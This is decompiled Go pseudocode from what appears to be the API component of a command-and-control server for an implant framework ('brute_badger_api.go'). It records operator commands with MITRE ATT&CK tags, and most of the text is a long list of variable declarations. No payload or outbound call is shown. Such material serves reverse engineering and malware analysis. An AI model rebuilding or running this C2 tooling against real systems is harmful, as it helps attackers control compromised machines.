          runtime.panicIndex(0, 0, 0);
        v105 = *(_QWORD *)v142._0;
        v94 = *(_QWORD *)(v142._0 + 8LL);
        v143 = strings.genSplit(v105, v94, &unk_910A68, 1, 0, -1);
        v101 = (_QWORD *)v143._0;
        v144 = strings.genSplit(v105, v94, &unk_910A68, 1, 0, -1);
        v100 = v144._0;
        v145 = strings.genSplit(v105, v94, &unk_910A68, 1, 0, -1);
        if ( v143._1 == 0 )
          runtime.panicIndex(0, v145._1, 0);
        if ( v144._1 <= 1u )
          runtime.panicIndex(1, v145._1, v144._1);
        if ( v145._1 <= 2u )
          runtime.panicIndex(2, v145._1, v145._1);
        v58 = runtime.concatstring5(
                0,
                *v101,
                v101[1],
                (unsigned int)&unk_910A68,
                1,
                *(_QWORD *)(v100 + 16),
                *(_QWORD *)(v100 + 24),
                (unsigned int)&unk_910A68,
                1,
                *(_QWORD *)(v145._0 + 32LL),
                *(_QWORD *)(v145._0 + 40LL));
        v112 = runtime.convTstring(v58, v59);
        v60 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v106, "full_cmd", 8);
        *v60 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v62 = runtime.gcWriteBarrier2();
          v61 = v112;
          *v62 = (void *)v112;
          v62[1] = (void *)v60[1];
        }
        else
        {
          v61 = v112;
        }
        v60[1] = v61;
        result = v90;
      }
      else
      {
        result = 0;
      }
      v51 = result;
    }
    if ( v51 != 0 )
    {
      v136 = runtime.mapaccess2_faststr(&`RTYPE_map[string][]interface {}`, qword_B59008, v123, v125);
      if ( v136._1 != 0 )
      {
        v112 = runtime.convTslice(*(_QWORD *)v136._0, *(_QWORD *)(v136._0 + 8LL), *(_QWORD *)(v136._0 + 16LL));
        v63 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v106, "mitre", 5);
        *v63 = &`RTYPE_[]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v65 = runtime.gcWriteBarrier2();
          v64 = v112;
          *v65 = (void *)v112;
          v65[1] = (void *)v63[1];
        }
        else
        {
          v64 = v112;
        }
        v63[1] = v64;
      }
      `p_[1]interface {}` = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
      (*`p_[1]interface {}`)[0].type = &`RTYPE_map[string]interface {}`;
      if ( dword_B89DB0 != 0 )
      {
        v67 = runtime.gcWriteBarrier1();
        v66 = (void *)v106;
        *v67 = (void *)v106;
      }
      else
      {
        v66 = (void *)v106;
      }
      v111 = (`interface {}` *)`p_[1]interface {}`;
      (*`p_[1]interface {}`)[0].data = v66;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v137 = runtime.mapaccess2_faststr(&`RTYPE_map[string]map[string][]interface {}`, qword_B590F0, v127, v129);
      if ( v137._1 != 0 )
      {
        v138 = runtime.mapaccess2_faststr(&`RTYPE_map[string][]interface {}`, *(_QWORD *)v137._0, v123, v125);
        if ( v138._1 != 0 )
        {
          v71 = *(_QWORD *)(v138._0 + 8LL);
          v72 = *(_QWORD *)(v138._0 + 16LL);
          v73 = v71 + 1;
          v74 = *(_QWORD *)v138._0;
          if ( v72 < v71 + 1 )
          {
            v98 = *(_QWORD *)(v138._0 + 8LL);
            v74 = runtime.growslice(1, &`RTYPE_interface {}`);
            v73 = v75;
            v71 = v98;
          }
          v93 = v72;
          v104 = (void *)v74;
          v92 = v73;
          runtime.typedslicecopy(
            (unsigned int)&`RTYPE_interface {}`,
            v74 + (((__int64)(v71 - v72) >> 63) & (16 * v71)),
            v73 - v71,
            (_DWORD)v111,
            1,
            v68,
            ((__int64)(v71 - v72) >> 63) & (16 * v71),
            v69,
            v70,
            v88);
          v76 = (_QWORD *)runtime.mapaccess1_faststr(
                            &`RTYPE_map[string]map[string][]interface {}`,
                            qword_B590F0,
                            v127,
                            v129);
          result = runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, *v76, v123, v125);
          *(_QWORD *)(result + 8) = v92;
          *(_QWORD *)(result + 16) = v93;
          if ( dword_B89DB0 != 0 )
          {
            v78 = runtime.gcWriteBarrier2();
            v77 = v104;
            *v78 = v104;
            v78[1] = *(void **)result;
          }
          else
          {
            v77 = v104;
          }
          *(_QWORD *)result = v77;
        }
        else
        {
          v79 = (_QWORD *)runtime.mapaccess1_faststr(
                            &`RTYPE_map[string]map[string][]interface {}`,
                            qword_B590F0,
                            v127,
                            v129);
          result = runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, *v79, v123, v125);
          *(_QWORD *)(result + 8) = 1;
          *(_QWORD *)(result + 16) = 1;
          if ( dword_B89DB0 != 0 )
          {
            v81 = runtime.gcWriteBarrier2();
            v80 = v111;
            *v81 = v111;
            v81[1] = *(void **)result;
          }
          else
          {
            v80 = v111;
          }
          *(_QWORD *)result = v80;
        }
      }
      else
      {
        v110 = runtime.makemap_small(v137._0);
        v82 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v110, v123, v125);
        v82[1] = &unk_1;
        v82[2] = &unk_1;
        if ( dword_B89DB0 != 0 )
        {
          v84 = runtime.gcWriteBarrier2();
          v83 = v111;
          *v84 = v111;
          v84[1] = *v82;
        }
        else
        {
          v83 = v111;
        }
        *v82 = v83;
        result = runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]interface {}`, qword_B590F0, v127, v129);
        if ( dword_B89DB0 != 0 )
        {
          v86 = runtime.gcWriteBarrier2();
          v85 = v110;
          *v86 = (void *)v110;
          v86[1] = *(void **)result;
        }
        else
        {
          v85 = v110;
        }
        *(_QWORD *)result = v85;
      }
      v87 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v87 != 0 )
        return `sync.(*Mutex).unlockSlow`(&stru_B898E8, v87);
    }
  }
  return result;
}


/* ---- main.parse_bgr_cmd  @ ./brute_badger_api.go:775  ---- */
// main.parse_bgr_cmd
_3__QWORDs __golang main.parse_bgr_cmd(
        __int64 a1,
        __int64 a2,
        void *a3,
        __int64 a4,
        const char *a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        char a9)
{
  __int64 v9; // r14
  _QWORD *v10; // rax
  __int64 *v11; // rdx
  __int64 v12; // rsi
  __int64 v13; // rdx
  bool v14; // zf
  char v15; // al
  bool v16; // cl
  char *v17; // rcx
  char *v18; // r8
  __int64 v19; // r9
  int v20; // r10d
  int v21; // r11d
  __int64 v22; // rdi
  __int64 v23; // rsi
  bool v24; // dl
  const char *v25; // rsi
  __int64 v26; // rdx
  __int64 v27; // rsi
  __int64 v28; // rax
  __int64 v29; // rbx
  _QWORD *v30; // r13
  __int64 v31; // r15
  __int64 v32; // rax
  __int64 v36; // rdx
  char v37; // al
  _DWORD *v38; // r12
  __int64 v39; // r12
  __int64 v40; // rdx
  __int64 v41; // r12
  _QWORD *v42; // r13
  int v43; // ecx
  int v44; // edi
  int v45; // esi
  __int64 v46; // r8
  __int64 v47; // rdx
  bool v48; // zf
  bool v49; // zf
  bool v50; // zf
  bool v51; // zf
  bool v52; // zf
  bool v53; // zf
  bool v54; // zf
  __int64 v55; // r13
  int v56; // ecx
  int v57; // edi
  int v58; // esi
  __int64 v59; // r8
  __int64 v60; // rdx
  bool v61; // zf
  bool v62; // zf
  bool v63; // zf
  __int64 v64; // r13
  int v65; // ecx
  int v66; // edi
  int v67; // esi
  int v68; // r11d
  __int64 v69; // r8
  __int64 v70; // r9
  __int64 v71; // rcx
  uint8 *v72; // rdx
  __int64 v73; // rbx
  char *v74; // rax
  bool v75; // zf
  bool v76; // zf
  bool v77; // zf
  int v78; // esi
  int v79; // r8d
  int v80; // r9d
  int v81; // r10d
  int v82; // r11d
  __int64 v83; // rax
  __int64 v84; // rax
  __int64 v85; // rax
  bool v86; // zf
  bool v87; // zf
  bool v88; // zf
  __int64 v89; // r12
  __int64 v90; // r13
  __int64 v91; // r12
  __int64 v92; // rdx
  __int16 *v93; // rdx
  __int64 v94; // r13
  void *v95; // rdx
  void *v96; // rdx
  __int64 v97; // r12
  __int64 v98; // rdx
  void *v99; // rdx
  void *v100; // rdx
  void *v101; // rdx
  __int64 v102; // rcx
  __int64 v103; // rdx
  const char *v104; // rsi
  __int64 v105; // rdi
  __int64 v106; // r8
  int v107; // r9d
  __int64 v108; // r10
  __int64 v109; // r11
  __int64 v110; // r12
  int v111; // ecx
  int v112; // edi
  int v113; // esi
  int v114; // r8d
  int v115; // r9d
  int v116; // r10d
  int v117; // r11d
  __int64 v118; // r12
  __int64 v119; // rdx
  __int64 v120; // rbx
  const char *v121; // rax
  __int64 v122; // rdx
  bool v123; // dl
  void **v124; // rax
  void *v125; // rdx
  __int64 v126; // r12
  _QWORD *v127; // rcx
  int str; // r13d
  int len; // r15d
  unsigned __int32 v130; // r12d
  __int64 v131; // rsi
  __int64 v132; // r8
  __int64 v133; // rcx
  __int64 v134; // rdx
  _QWORD *v135; // rax
  _QWORD *v136; // rax
  __int64 *v137; // rcx
  __int64 v138; // rbx
  __int64 v139; // rax
  __int64 v140; // rax
  __int64 v141; // rax
  __int64 v142; // rax
  char *v143; // rcx
  const char *v144; // rbx
  char *v145; // rsi
  __int64 v146; // rdi
  _QWORD *v147; // r8
  _BOOL8 v148; // rcx
  int data; // ecx
  int v150; // edi
  int v151; // esi
  int v152; // r8d
  int v153; // r9d
  int v154; // r10d
  int v155; // r11d
  _QWORD *v156; // rax
  __int64 *v157; // rax
  __int64 v158; // rdx
  __int64 v159; // rax
  int v160; // ecx
  __int64 v161; // rbx
  int v162; // edi
  int v163; // esi
  int v164; // r8d
  int v165; // r9d
  int v166; // r10d
  int v167; // r11d
  __int64 v168; // rcx
  __int64 v169; // rdx
  __int64 v170; // rbx
  _QWORD *v171; // rax
  signed __int64 *v172; // rax
  __int64 v173; // rdx
  __int64 v174; // rax
  __int64 v175; // rcx
  __int64 v176; // rdx
  __int64 v177; // rbx
  __int64 v178; // r12
  __int64 v179; // r13
  __int64 v180; // rdx
  _QWORD *v181; // r8
  __int64 v182; // rcx
  char *v183; // rsi
  __int64 v184; // rdi
  unsigned __int64 v185; // r9
  __int64 v186; // r13
  int v187; // r8d
  __int64 v188; // rax
  unsigned __int64 v189; // rcx
  void *v190; // rdx
  __int64 v191; // rsi
  __int64 v192; // rdi
  __int64 v193; // rax
  void *v194; // rdx
  __int64 v195; // r11
  __int64 v196; // rsi
  __int64 v197; // rax
  __int64 v198; // rbx
  __int64 v199; // rbx
  __int64 v200; // r13
  __int64 v201; // r9
  void *v202; // r10
  __int64 v203; // rbx
  __int64 v204; // rdx
  __int64 v205; // rbx
  const __int16 *v206; // rax
  __int64 v207; // rsi
  __int16 *v208; // rcx
  __int64 v209; // r12
  __int64 v210; // rdx
  __int64 v211; // rsi
  __int64 v212; // rsi
  __int64 v213; // rsi
  __int64 v214; // rsi
  __int64 v215; // rsi
  __int64 v216; // r8
  __int64 v217; // r8
  __int64 v218; // r8
  __int64 v219; // r8
  __int64 v220; // r12
  __int64 v221; // rdx
  __int64 v222; // rsi
  __int64 v223; // rsi
  int v224; // esi
  int v225; // r8d
  int v226; // r9d
  int v227; // r10d
  int v228; // r11d
  __int64 v229; // rcx
  char *v230; // rdx
  __int64 v231; // rax
  __int64 v232; // rax
  __int64 v233; // r12
  _WORD *v234; // r13
  int v235; // edi
  int v236; // esi
  int v237; // r8d
  int v238; // r9d
  int v239; // r10d
  int v240; // r11d
  sync.Mutex *v241; // rcx
  __int64 v242; // rbx
  __int64 *v243; // rax
  __int64 v244; // rbx
  __int64 v245; // rax
  __int64 *v246; // rax
  __int64 v247; // rdx
  __int64 v248; // rsi
  __int64 v249; // rax
  __int64 v250; // rdx
  __int64 v251; // r12
  void *v252; // rdx
  void *v253; // rdx
  void *v254; // rdx
  bool v255; // zf
  void *v256; // rdx
  void **v257; // rax
  unsigned __int64 v258; // rcx
  uint8 *v259; // rdx
  void **v260; // r11
  unsigned __int64 v261; // rcx
  signed __int64 v262; // rdx
  __int64 v263; // rax
  void **v264; // r11
  unsigned __int64 v265; // rsi
  __int64 v266; // r13
  signed __int64 v267; // r15
  void **v268; // rax
  unsigned __int64 v269; // rcx
  uint8 *v270; // rdx
  void **v271; // r11
  __int64 v272; // rax
  void **v273; // r11
  unsigned __int64 v274; // r13
  unsigned __int64 v275; // r10
  __int64 v276; // rax
  unsigned __int64 v277; // rcx
  unsigned __int64 v278; // rbx
  __int64 v279; // rbx
  __int64 v280; // rdx
  __int64 v281; // r12
  void *v282; // rdx
  void *v283; // rdx
  void *v284; // rdx
  void *v285; // rdx
  void *v286; // rdx
  __int64 v287; // r12
  __int64 v288; // r13
  _QWORD *v289; // rdx
  void **v290; // r11
  _QWORD *v291; // rdx
  void **v292; // r11
  __int64 v293; // rdx
  _QWORD *v294; // rsi
  __int64 v295; // rdi
  const char *v296; // r8
  __int64 v297; // r12
  const char *v298; // r13
  __int64 v299; // r12
  __int64 v300; // r13
  _QWORD *v301; // rax
  _QWORD *v302; // rax
  __int64 v303; // rax
  unsigned __int64 v304; // rcx
  void *v305; // rdx
  __int64 v306; // rsi
  __int64 v307; // rdi
  __int64 v308; // rax
  void *v309; // rdx
  int v310; // r9d
  __int64 v311; // r10
  __int64 v312; // rsi
  __int64 v313; // rax
  __int64 v314; // rbx
  __int64 v315; // rdx
  uint8 *v316; // rsi
  __int64 v317; // rbx
  _QWORD *v318; // rax
  char *v319; // rcx
  __int64 v320; // rdx
  uint8 *v321; // rsi
  _QWORD *v322; // rax
  _QWORD *v323; // rax
  __int64 v324; // rbx
  _QWORD *v325; // rax
  char *v326; // rcx
  __int64 v327; // rdx
  uint8 *v328; // rsi
  _QWORD *v329; // rax
  _QWORD *v330; // rax
  __int64 v331; // rbx
  uint8 *v332; // rax
  int v333; // r11d
  __int64 v334; // rbx
  _QWORD *v335; // rax
  __int64 v336; // rax
  unsigned __int64 v337; // rcx
  signed __int64 v338; // rdx
  __int64 v339; // rdi
  signed __int64 v340; // rbx
  uint8 *v341; // rax
  __int64 v342; // rdi
  __int64 v343; // rdx
  __int64 v344; // rbx
  __int64 v345; // rcx
  __int64 v346; // rbx
  int v347; // edi
  int v348; // esi
  int v349; // r8d
  int v350; // r9d
  int v351; // r10d
  int v352; // r11d
  _QWORD *v353; // rax
  _QWORD *v354; // rax
  __int64 v355; // rdx
  _QWORD *v356; // rax
  _QWORD *v357; // rax
  _QWORD *v358; // rax
  _QWORD *v359; // rax
  __int64 v360; // rdx
  unsigned __int64 v361; // rax
  int v362; // ecx
  __int64 v363; // rbx
  int v364; // edi
  int v365; // esi
  int v366; // r8d
  int v367; // r9d
  int v368; // r10d
  int v369; // r11d
  _QWORD *v370; // rdx
  __int64 v371; // rbx
  _QWORD *v372; // rax
  _QWORD *v373; // rax
  _QWORD *v374; // rax
  _QWORD *v375; // rax
  _QWORD *v376; // rax
  __int64 *v377; // rax
  __int64 v378; // rdx
  __int64 v379; // rsi
  __int64 v380; // r8
  _QWORD *v381; // rax
  __int64 *v382; // rax
  __int64 v383; // rdx
  __int64 v384; // rax
  const char *v385; // rcx
  __int64 v386; // rcx
  uint8 *v387; // rdx
  void **v388; // rdx
  void **v389; // r11
  void **v390; // rdx
  void **v391; // r11
  __int64 *v392; // rax
  unsigned __int64 v393; // rbx
  char *v394; // rdx
  __int64 v395; // rax
  __int64 *v396; // rdx
  __int64 v397; // rcx
  void **v398; // r11
  __int64 v399; // rax
  uint8 *v400; // r12
  void **v401; // r11
  __int64 *v402; // r12
  __int64 v403; // rax
  __int64 v404; // rax
  __int64 v405; // rax
  char v406; // al
  __int64 v407; // r11
  __int64 v408; // r13
  _QWORD *v409; // rax
  _QWORD *v410; // rax
  void *v411; // rdx
  __int64 v412; // rbx
  __int64 v413; // rbx
  char v414; // al
  char v415; // al
  char v416; // al
  char v417; // al
  char v418; // al
  __int64 v419; // rax
  __int64 v420; // rax
  int v421; // eax
  int v422; // ecx
  int v423; // ebx
  int v424; // edi
  int v425; // esi
  int v426; // r8d
  int v427; // r9d
  int v428; // r10d
  int v429; // r11d
  __int64 v430; // rax
  __int64 v431; // rcx
  const char *v432; // rbx
  __int64 v433; // rbx
  const char *v434; // rax
  unsigned __int32 v435; // edx
  __int64 v436; // r8
  __int64 v437; // rdx
  _QWORD *j; // rdx
  __int64 v439; // rbx
  uint8 *v440; // rbx
  void **v441; // r11
  uint8 *v442; // rbx
  void **v443; // r11
  uint8 *v444; // rbx
  void **v445; // r11
  uint8 *v446; // rbx
  void **v447; // r11
  _QWORD *v448; // r10
  __int64 v449; // rcx
  char v450; // al
  __int64 v451; // rbx
  int v452; // ecx
  int v453; // edi
  int v454; // esi
  int v455; // r8d
  int v456; // r9d
  int v457; // r10d
  int v458; // r11d
  __int64 v459; // r8
  __int64 v460; // rdx
  _QWORD *i; // rdx
  __int64 v462; // rbx
  uint8 *v463; // rbx
  void **v464; // r11
  uint8 *v465; // rbx
  void **v466; // r11
  _QWORD *v467; // r10
  __int64 v468; // rcx
  char v469; // al
  __int64 v470; // rbx
  int v471; // ecx
  int v472; // edi
  int v473; // esi
  int v474; // r8d
  int v475; // r9d
  int v476; // r10d
  int v477; // r11d
  __int64 v478; // r10
  __int64 v479; // rcx
  uint8 *v480; // r11
  __int64 v481; // r12
  __int64 v482; // rax
  unsigned __int64 v483; // rbx
  char *v484; // rcx
  __int64 v485; // r13
  uint8 *v486; // rcx
  void **v487; // r11
  __int64 v488; // r8
  __int64 v489; // rdx
  __int64 v490; // rdx
  unsigned __int64 v491; // rax
  int v492; // ecx
  __int64 v493; // rbx
  int v494; // edi
  int v495; // esi
  int v496; // r8d
  int v497; // r9d
  int v498; // r10d
  int v499; // r11d
  __int64 v500; // rcx
  __int64 v501; // rdx
  __int64 v502; // rsi
  __int64 v503; // rdx
  __int64 v504; // r12
  signed __int64 v505; // r13
  signed __int64 v506; // rcx
  unsigned __int64 v507; // rdi
  __int64 v508; // r8
  __int64 v509; // r9
  char v510; // r10
  unsigned __int8 v511; // r10
  unsigned __int64 v512; // rdx
  int v513; // r10d
  int v514; // r11d
  __int64 v515; // rbx
  int v516; // edi
  int v517; // esi
  int v518; // r8d
  int v519; // r9d
  int v520; // r10d
  int v521; // r11d
  int v522; // eax
  int v523; // ecx
  int v524; // ebx
  int v525; // edi
  int v526; // esi
  int v527; // r8d
  int v528; // r9d
  int v529; // r10d
  int v530; // r11d
  _QWORD *v531; // rax
  __int64 v532; // rax
  int v533; // edi
  int v534; // esi
  int v535; // r8d
  int v536; // r9d
  int v537; // r10d
  int v538; // r11d
  `os/exec.Cmd` *v539; // rax
  __int64 v540; // rax
  __int64 v541; // rax
  uint8 *v542; // rcx
  void **v543; // r11
  __int64 v544; // rbx
  __int64 v545; // rax
  uint8 *v546; // rcx
  void **v547; // r11
  int v548; // eax
  int v549; // ecx
  int v550; // ebx
  int v551; // edi
  int v552; // esi
  int v553; // r8d
  int v554; // r9d
  int v555; // r10d
  int v556; // r11d
  `os/exec.Cmd` *v557; // rax
  __int64 v558; // rax
  __int64 v559; // rax
  __int64 v560; // rdx
  __int64 v561; // rsi
  __int64 v562; // rcx
  __int64 v563; // rdx
  _QWORD *v564; // rax
  _QWORD *v565; // rax
  __int64 *v566; // rcx
  __int64 v567; // rbx
  __int64 v568; // rax
  __int64 v569; // rax
  __int64 v570; // rax
  const char *v571; // r12
  int v572; // eax
  int v573; // ebx
  int v574; // edi
  int v575; // esi
  int v576; // r8d
  int v577; // r9d
  int v578; // r10d
  int v579; // r11d
  __int64 v580; // r8
  _QWORD *v581; // rax
  const char *v582; // rax
  __int64 v583; // rbx
  const char *v584; // rax
  __int64 v585; // rbx
  const char *v586; // rax
  __int64 v587; // rbx
  unsigned __int64 v588; // rbx
  uint8 *v589; // rax
  __int64 v590; // rbx
  __int64 v591; // rax
  __int64 v592; // rbx
  __int64 v593; // rbx
  __int64 v594; // r11
  int tab; // ebx
  char *v596; // rax
  __int64 v597; // rbx
  char *v598; // rax
  __int64 v599; // rbx
  uint8 *v600; // rax
  __int64 v601; // rbx
  uint8 *v602; // rax
  __int64 v603; // rbx
  __int64 v604; // rbx
  int v605; // ebx
  int v606; // ecx
  int v607; // edi
  int v608; // esi
  int v609; // r8d
  int v610; // r9d
  int v611; // r10d
  int v612; // r11d
  const char *v613; // rax
  __int64 v614; // rbx
  __int64 v615; // rax
  __int64 v616; // rbx
  char *v617; // rax
  __int64 v618; // rbx
  uint8 *v619; // rax
  __int64 v620; // rbx
  _QWORD *v621; // rax
  __int64 v622; // rbx
  char *v623; // rcx
  uint8 *v624; // rax
  __int64 v625; // rbx
  uint8 *v626; // rax
  __int64 v627; // rbx
  __int64 v628; // rax
  __int64 v629; // rbx
  __int64 v630; // rax
  __int64 v631; // rcx
  __int64 v632; // rax
  __int64 v633; // rbx
  __int64 v634; // rax
  __int64 v635; // rbx
  __int64 v636; // rcx
  char *v637; // rax
  __int64 v638; // rax
  __int64 v639; // rbx
  uint8 *v640; // rax
  __int64 v641; // rbx
  uint8 *v642; // rax
  __int64 v643; // rbx
  _QWORD *v644; // rax
  __int64 v645; // rbx
  uint8 *v646; // rax
  __int64 v647; // rbx
  __int64 v648; // rax
  unsigned __int64 v649; // rbx
  __int64 v650; // rax
  __int64 v651; // rbx
  char v652; // [rsp+10h] [rbp-1490h]
  _BYTE v653[197]; // [rsp+30h] [rbp-1470h] BYREF
  unsigned __int8 v654; // [rsp+F5h] [rbp-13ABh]
  unsigned __int8 v655; // [rsp+F6h] [rbp-13AAh]
  bool v656; // [rsp+F7h] [rbp-13A9h]
  char v657; // [rsp+F8h] [rbp-13A8h]
  unsigned __int8 v658; // [rsp+F9h] [rbp-13A7h]
  bool v659; // [rsp+FAh] [rbp-13A6h]
  char v660; // [rsp+FBh] [rbp-13A5h]
  _BYTE v661[5]; // [rsp+FCh] [rbp-13A4h] BYREF
  _BYTE v662[5]; // [rsp+101h] [rbp-139Fh] BYREF
  _BYTE v663[5]; // [rsp+106h] [rbp-139Ah] BYREF
  _BYTE v664[5]; // [rsp+10Bh] [rbp-1395h] BYREF
  __int64 v665; // [rsp+110h] [rbp-1390h]
  __int64 v666; // [rsp+118h] [rbp-1388h]
  __int64 v667; // [rsp+120h] [rbp-1380h]
  char *v668; // [rsp+128h] [rbp-1378h]
  unsigned __int64 v669; // [rsp+130h] [rbp-1370h]
  __int64 v670; // [rsp+138h] [rbp-1368h]
  unsigned __int64 v671; // [rsp+140h] [rbp-1360h]
  unsigned __int64 v672; // [rsp+148h] [rbp-1358h]
  __int64 v673; // [rsp+150h] [rbp-1350h]
  __int64 v674; // [rsp+158h] [rbp-1348h]
  __int64 v675; // [rsp+160h] [rbp-1340h]
  __int64 v676; // [rsp+168h] [rbp-1338h]
  __int64 v677; // [rsp+170h] [rbp-1330h]
  __int64 v678; // [rsp+178h] [rbp-1328h]
  __int64 v679; // [rsp+180h] [rbp-1320h]
  __int64 v680; // [rsp+188h] [rbp-1318h]
  __int64 v681; // [rsp+190h] [rbp-1310h]
  __int64 v682; // [rsp+198h] [rbp-1308h]
  __int64 v683; // [rsp+1A0h] [rbp-1300h]
  __int64 v684; // [rsp+1A8h] [rbp-12F8h]
  __int64 v685; // [rsp+1B0h] [rbp-12F0h]
  __int64 v686; // [rsp+1B8h] [rbp-12E8h]
  __int64 v687; // [rsp+1C0h] [rbp-12E0h]
  unsigned __int64 v688; // [rsp+1C8h] [rbp-12D8h]
  unsigned __int64 v689; // [rsp+1D0h] [rbp-12D0h]
  unsigned __int64 v690; // [rsp+1D8h] [rbp-12C8h]
  unsigned __int64 v691; // [rsp+1E0h] [rbp-12C0h]
  __int64 v692; // [rsp+1E8h] [rbp-12B8h]
  char *v693; // [rsp+1F0h] [rbp-12B0h]
  __int64 v694; // [rsp+1F8h] [rbp-12A8h]
  signed __int64 v695; // [rsp+200h] [rbp-12A0h]
  signed __int64 v696; // [rsp+208h] [rbp-1298h]
  __int64 v697; // [rsp+210h] [rbp-1290h]
  __int64 v698; // [rsp+218h] [rbp-1288h]
  __int64 v699; // [rsp+220h] [rbp-1280h]
  signed __int64 v700; // [rsp+228h] [rbp-1278h]
  __int64 v701; // [rsp+230h] [rbp-1270h]
  signed __int64 v702; // [rsp+238h] [rbp-1268h]
  __int64 v703; // [rsp+240h] [rbp-1260h]
  __int64 v704; // [rsp+248h] [rbp-1258h]
  __int64 v705; // [rsp+250h] [rbp-1250h]
  __int64 v706; // [rsp+258h] [rbp-1248h]
  __int64 v707; // [rsp+260h] [rbp-1240h]
  __int64 v708; // [rsp+268h] [rbp-1238h]
  __int64 v709; // [rsp+270h] [rbp-1230h]
  __int64 v710; // [rsp+278h] [rbp-1228h]
  __int64 v711; // [rsp+280h] [rbp-1220h]
  __int64 v712; // [rsp+288h] [rbp-1218h]
  __int64 v713; // [rsp+290h] [rbp-1210h]
  __int64 v714; // [rsp+298h] [rbp-1208h]
  __int64 v715; // [rsp+2A0h] [rbp-1200h]
  __int64 v716; // [rsp+2A8h] [rbp-11F8h]
  __int64 v717; // [rsp+2B0h] [rbp-11F0h]
  __int64 v718; // [rsp+2B8h] [rbp-11E8h]
  __int64 v719; // [rsp+2C0h] [rbp-11E0h]
  __int64 v720; // [rsp+2C8h] [rbp-11D8h]
  __int64 v721; // [rsp+2D0h] [rbp-11D0h]
  __int64 v722; // [rsp+2D8h] [rbp-11C8h]
  __int64 v723; // [rsp+2E0h] [rbp-11C0h]
  __int64 v724; // [rsp+2E8h] [rbp-11B8h]
  __int64 v725; // [rsp+2F0h] [rbp-11B0h]
  __int64 v726; // [rsp+2F8h] [rbp-11A8h]
  __int64 v727; // [rsp+300h] [rbp-11A0h]
  signed __int64 v728; // [rsp+308h] [rbp-1198h]
  signed __int64 v729; // [rsp+310h] [rbp-1190h]
  signed __int64 v730; // [rsp+318h] [rbp-1188h]
  signed __int64 cap; // [rsp+320h] [rbp-1180h]
  signed __int64 v732; // [rsp+328h] [rbp-1178h]
  unsigned __int64 v733; // [rsp+330h] [rbp-1170h]
  __int64 v734; // [rsp+338h] [rbp-1168h]
  __int64 v735; // [rsp+340h] [rbp-1160h]
  __int64 v736; // [rsp+348h] [rbp-1158h]
  __int64 v737; // [rsp+350h] [rbp-1150h]
  __int64 v738; // [rsp+358h] [rbp-1148h]
  __int64 v739; // [rsp+360h] [rbp-1140h]
  __int64 v740; // [rsp+368h] [rbp-1138h]
  __int64 v741; // [rsp+370h] [rbp-1130h]
  __int64 v742; // [rsp+378h] [rbp-1128h]
  __int64 v743; // [rsp+380h] [rbp-1120h]
  unsigned __int64 v744; // [rsp+388h] [rbp-1118h]
  __int64 v745; // [rsp+390h] [rbp-1110h]
  __int64 v746; // [rsp+398h] [rbp-1108h]
  __int64 v747; // [rsp+3A0h] [rbp-1100h]
  __int64 v748; // [rsp+3A8h] [rbp-10F8h]
  __int64 v749; // [rsp+3B0h] [rbp-10F0h]
  __int64 v750; // [rsp+3B8h] [rbp-10E8h]
  __int64 v751; // [rsp+3C0h] [rbp-10E0h]
  __int64 v752; // [rsp+3C8h] [rbp-10D8h]
  __int64 v753; // [rsp+3D0h] [rbp-10D0h]
  __int64 v754; // [rsp+3D8h] [rbp-10C8h]
  __int64 v755; // [rsp+3E0h] [rbp-10C0h]
  __int64 v756; // [rsp+3E8h] [rbp-10B8h]
  __int64 v757; // [rsp+3F0h] [rbp-10B0h]
  __int64 v758; // [rsp+3F8h] [rbp-10A8h]
  __int64 v759; // [rsp+400h] [rbp-10A0h]
  __int64 v760; // [rsp+408h] [rbp-1098h]
  __int64 v761; // [rsp+410h] [rbp-1090h]
  __int64 v762; // [rsp+418h] [rbp-1088h]
  __int64 v763; // [rsp+420h] [rbp-1080h]
  __int64 v764; // [rsp+428h] [rbp-1078h]
  __int64 v765; // [rsp+430h] [rbp-1070h]
  __int64 v766; // [rsp+438h] [rbp-1068h]
  __int64 v767; // [rsp+440h] [rbp-1060h]
  signed __int64 v768; // [rsp+448h] [rbp-1058h]
  signed __int64 v769; // [rsp+450h] [rbp-1050h]
  __int64 v770; // [rsp+458h] [rbp-1048h]
  __int64 v771; // [rsp+460h] [rbp-1040h]
  unsigned __int64 v772; // [rsp+468h] [rbp-1038h]
  unsigned __int64 v773; // [rsp+470h] [rbp-1030h]
  unsigned __int64 v774; // [rsp+478h] [rbp-1028h]
  __int64 v775; // [rsp+480h] [rbp-1020h]
  __int64 v776; // [rsp+488h] [rbp-1018h]
  __int64 v777; // [rsp+490h] [rbp-1010h]
  __int64 v778; // [rsp+498h] [rbp-1008h]
  __int64 v779; // [rsp+4A0h] [rbp-1000h]
  __int64 v780; // [rsp+4A8h] [rbp-FF8h]
  __int64 v781; // [rsp+4B0h] [rbp-FF0h]
  __int64 v782; // [rsp+4B8h] [rbp-FE8h]
  unsigned __int64 v783; // [rsp+4C0h] [rbp-FE0h]
  unsigned __int64 v784; // [rsp+4C8h] [rbp-FD8h]
  __int64 v785; // [rsp+4D0h] [rbp-FD0h]
  __int64 v786; // [rsp+4D8h] [rbp-FC8h]
  __int64 v787; // [rsp+4E0h] [rbp-FC0h]
  __int64 v788; // [rsp+4E8h] [rbp-FB8h]
  char *v789; // [rsp+4F0h] [rbp-FB0h]
  __int64 v790; // [rsp+4F8h] [rbp-FA8h]
  __int64 v791; // [rsp+500h] [rbp-FA0h]
  __int64 v792; // [rsp+508h] [rbp-F98h]
  __int64 v793; // [rsp+510h] [rbp-F90h]
  __int64 v794; // [rsp+518h] [rbp-F88h]
  __int64 v795; // [rsp+520h] [rbp-F80h]
  __int64 v796; // [rsp+528h] [rbp-F78h]
  __int64 v797; // [rsp+530h] [rbp-F70h]
